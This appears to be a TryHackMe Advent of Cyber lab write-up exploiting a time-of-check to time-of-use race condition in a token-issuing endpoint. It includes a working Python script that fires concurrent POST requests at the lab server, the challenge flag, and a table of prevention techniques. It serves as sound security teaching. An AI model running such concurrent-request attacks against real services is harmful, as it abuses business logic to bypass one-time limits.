# 🍪 Day 12 – Last Cookie Standing

| | |
|---|---|
| **Room** | [Last Cookie Standing](https://tryhackme.com/room/raceconditions-aoc2026-k7m4qz9x2p) |
| **Category** | Web Security - Race Conditions |
| **Difficulty** | 🟢 Easy |
| **Status** | ✅ Completed |

---

## 📑 Table of Contents

1. [Objective](#objective)
2. [Walkthrough](#walkthrough)
3. [Flag](#flag)
4. [Understanding the Root Cause](#understanding-the-root-cause)
5. [What I Learned](#what-i-learned)
6. [Conclusion](#conclusion)

---

## Objective

> 🎯 Investigate a race condition in the Wareville Incident Review Portal that allows multiple investigation tokens to be generated for a single report.

The goal is to identify the vulnerable endpoint, send concurrent HTTP requests, confirm the duplicate token generation, and retrieve the flag.

---

## Walkthrough

### 1. Understanding the Vulnerability

A **race condition** occurs when multiple requests interact with the same resource at nearly the same time, before the application has finished updating its state.

In this challenge, the backend follows this sequence:

1. Check whether the report already has an investigation token.
2. Generate an investigation token.
3. Mark the report as processed.

> 🚨 The problem is that multiple requests can pass the initial validation before the backend updates the report state. As a result, several requests can independently generate tokens for the same report.

### 2. Exploring the Incident Review Portal

After starting the AttackBox and lab machine, I accessed the Wareville Incident Review Portal:

```text
http://10.129.147.255/
```

The portal displayed **Suspicious Report #12**, containing the following information:

| Field | Value |
|---|---|
| **Title** | Suspicious login activity detected |
| **Source** | Wareville Town Hall Portal |
| **Failed Logins** | 12 |
| **Unknown IP** | Yes |
| **Sensitive Endpoint** | `/admin/reports` |
| **Risk Level** | High |
| **Recommendation** | Issue investigation token |

The AI-assisted reviewer classified the report as high risk and recommended issuing an investigation token.

> 💡 However, the AI classifier was not responsible for the vulnerability. It only provided a recommendation; the backend was responsible for enforcing the one-token rule.

### 3. Testing Normal Behaviour

I first clicked **Issue Investigation Token** once.

> ✅ The portal successfully generated an investigation token and changed the report status to indicate that a token had been issued.

I then clicked the button again.

> 🚫 The backend rejected the second attempt because the report had already been processed.

This confirmed that sequential requests did not normally generate duplicate tokens.

Before testing the vulnerability, I clicked **Reset Lab** to restore the report to its initial state.

### 4. Identifying the Sensitive Endpoint

Using the portal's token-generation functionality, I identified the HTTP request responsible for issuing an investigation token:

```http
POST /api/reports/12/issue-token
```

The complete endpoint was:

```text
http://10.129.147.255/api/reports/12/issue-token
```

**Breaking down the request:**

| Part | Meaning |
|---|---|
| `POST` | The HTTP method used to perform the action |
| `/api/reports/12/issue-token` | The token-generation endpoint |
| `12` | Identifies the report being processed |

> The endpoint should generate only **one** investigation token for report #12.

### 5. Exploiting the Race Condition

Instead of clicking the button repeatedly, I used Python's `concurrent.futures` module to send multiple requests simultaneously.

I created a script using `requests` and `ThreadPoolExecutor` to issue ten concurrent HTTP POST requests to the vulnerable endpoint.

```python
import concurrent.futures
import requests

URL = "http://10.129.147.255/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

**How the script works:**

1. Imports `concurrent.futures` for concurrent execution.
2. Imports `requests` to send HTTP requests.
3. Defines the vulnerable token-generation endpoint.
4. Creates the `issue_token()` function, which sends a POST request and returns the JSON response.
5. Uses `ThreadPoolExecutor(max_workers=10)` to execute ten requests concurrently.
6. Prints the response from every request.

> 🎯 The objective was to make multiple requests reach the backend before it could update the report's state.

![Python script sending concurrent requests and generating multiple investigation tokens](race-condition-exploit.png)

### 6. Confirming the Race Condition

The script returned **ten successful responses**.

Every response contained:

```json
{
    "ai_risk": "High",
    "message": "Investigation token issued.",
    "status": "success",
    "token": "INV-12-..."
}
```

> 🚨 Each request generated a **different** investigation token, even though all requests targeted the same report.

I then returned to the portal and refreshed the page. The portal displayed:

- ⚠️ **Duplicate tokens detected**
- ✅ **Token issued:** Yes
- 🚫 **Security rule violated**
- 🏁 **Race condition detected**

The Token History table contained ten different tokens associated with report #12.

> This confirmed that the backend had allowed multiple requests to pass validation before updating the report's state.

![Wareville portal confirming the race condition, displaying ten duplicate investigation tokens and the flag](duplicate-tokens.png)

### 7. Retrieving the Flag

After detecting the duplicate tokens, the portal displayed the investigation completion message and revealed the flag.

---

## Flag

```text
THM{one_token_too_many}
```

---

## Understanding the Root Cause

The vulnerability was caused by a lack of proper concurrency control in the backend.

> ⚠️ The application checked whether a token existed and then generated a new one as separate operations. Multiple requests could therefore pass the initial check before the state change was recorded.

This is commonly associated with a **Time-of-Check to Time-of-Use (TOCTOU)** race condition.

### How to Prevent This Vulnerability

| Technique | Description |
|---|---|
| ⚛️ **Atomic operations** | Perform validation and state changes as one indivisible operation |
| 🔒 **Database locking** | Prevent concurrent requests from processing the same report simultaneously |
| 🔄 **Database transactions** | Ensure that token creation and report-state updates are handled consistently |
| 🔑 **Unique constraints** | Enforce the one-token-per-report rule at the database level |
| 🔁 **Idempotency controls** | Ensure repeated requests for the same operation do not create additional tokens |

> 🛡️ The backend must enforce the security rule independently of the AI classifier: **one report must generate only one valid investigation token, even when multiple requests arrive simultaneously.**

---

## What I Learned

- What race conditions are and how they affect web applications.
- How concurrent HTTP requests can expose backend timing vulnerabilities.
- How to use Python's `concurrent.futures` and `requests` libraries to test an endpoint concurrently.
- How a TOCTOU vulnerability can allow multiple operations to pass the same validation.
- Why backend security controls must enforce application rules independently of AI recommendations.
- Why atomic operations, database transactions, locking, and idempotency are important for preventing race conditions.

---

## Conclusion

Day 12 demonstrated how a race condition can bypass an application's intended business logic without directly bypassing its authentication or authorization mechanisms.

By sending ten concurrent POST requests to the token-generation endpoint, I successfully generated ten investigation tokens for a single report.

> The vulnerability was confirmed through the portal's Token History, which revealed the duplicate tokens and the challenge flag.

### ✅ Day 12 completed.

---

*Writeup by Soulaimane (putbullet) – Advent of Cyber 2026.*
